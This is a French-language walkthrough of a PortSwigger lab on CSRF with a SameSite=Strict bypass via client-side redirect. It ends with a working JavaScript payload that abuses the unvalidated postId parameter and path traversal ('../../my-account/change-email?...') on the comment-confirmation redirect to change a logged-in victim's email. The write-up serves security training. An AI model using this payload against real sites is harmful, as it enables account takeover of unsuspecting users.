---
icon: repeat
---

# SameSite Strict — contournement via redirection côté client

### SameSite Strict bypass via client-side redirect

{% embed url="https://portswigger.net/web-security/csrf/bypassing-samesite-restrictions/lab-samesite-strict-bypass-via-client-side-redirect" %}

Le formulaire _change email_ du labo est vulnérable au CSRF. L’objectif est de provoquer le changement de l’adresse e-mail de la victime en hébergeant l’exploit sur l’exploit server fourni.

**Accès de test**\
Compte utilisé dans le labo : `wiener:peter`

### Observations principales

1. La fonctionnalité de changement d’e-mail fonctionne via une requête GET de ce type :

```
/my-account/change-email?email=test@test.com&submit=1
```

<figure><img src="../../.gitbook/assets/{F725B8E6-39FA-4AB5-B021-83E05A2866ED}.png" alt=""><figcaption></figcaption></figure>

En envoyant une redirection JavaScript comme :

```javascript
<script>
location="https://0a75004904ecc7828082cb3b00cc0068.web-security-academy.net/my-account/change-email?email=hack@test.com&submit=1";
</script>
```

* la page demande de s’authentifier si l’utilisateur n’est pas connecté — la requête n’embarque pas la cookie de session lorsqu’elle provient d’un autre site.

<figure><img src="../../.gitbook/assets/{40D344CB-B245-47BB-978B-67395A966759}.png" alt="" width="563"><figcaption></figcaption></figure>

L’en-tête `Set-Cookie` contient `SameSite=Strict`, ce qui empêche l’envoi de la cookie de session lors de navigations initiées depuis un autre contexte (cross-site), bloquant normalement les attaques par redirection classiques.

<figure><img src="../../.gitbook/assets/{40E7CE84-9F58-4CE0-ABBA-C36450709733}.png" alt=""><figcaption></figcaption></figure>

### Zone exploitée (commentaires → confirmation → redirection)

1. Il existe une zone de commentaires qui redirige ensuite vers :

<figure><img src="../../.gitbook/assets/{5A780B31-5971-4D76-905D-3D15A05DA61D}.png" alt="" width="563"><figcaption></figcaption></figure>

```
post/comment/confirmation?postId=8
```

<figure><img src="../../.gitbook/assets/{F8EFB3C0-8422-4F58-A261-EA208AEDD2FE}.png" alt=""><figcaption></figcaption></figure>

Un script sur la page de confirmation extrait le paramètre `postId` et redirige après 3 secondes vers le post correspondant :

```javascript
redirectOnConfirmation = (blogPath) => {
    setTimeout(() => {
        const url = new URL(window.location);
        const postId = url.searchParams.get("postId");
        window.location = blogPath + '/' + postId;
    }, 3000);
}
```

<figure><img src="../../.gitbook/assets/{FF4DA673-40BE-4323-A16B-79A11BAD3B25}.png" alt="" width="353"><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{BA448886-F21F-4DC4-AFE8-B2E111BBA46C}.png" alt=""><figcaption></figcaption></figure>

```javascript
window.location = blogPath + '/' + postId;
```

```
window.location = blogPath + '/' + ../my-account;
```

En observant ce comportement, on note que le `postId` n’est pas contraint strictement : si on modifie sa valeur (par ex. `test`), la redirection se fait vers `.../test` sans validation apparente.

#### Contournement du SameSite Strict via chemin manipulé

Idée : remplacer la redirection vers `blogPath + '/' + postId` par un `postId` contenant des segments relatifs `..` pour atteindre un chemin du site cible (back-directory), par exemple :

`/post/comment/confirmation?postId=../my-account`

* la redirection mène alors vers un répertoire supérieur sans bloquer la cookie de session.

<figure><img src="../../.gitbook/assets/{F1ABC765-E66E-4261-BE0B-43E5E79F14C6}.png" alt="" width="563"><figcaption></figcaption></figure>

En construisant un `postId` plus spécifique, on vise directement la fonction de changement d’e-mail :

```
/post/comment/confirmation?postId=../../my-account/change-email?email=hack@jordann.com%26submit=1
```

Redirection simple vers la page de changement d’e-mail :

```javascript
<script>
location="https://0a75004904ecc7828082cb3b00cc0068.web-security-academy.net/post/comment/confirmation?postId=../../my-account/change-email?email=hack@jordann.com%26submit=1";
</script>
```
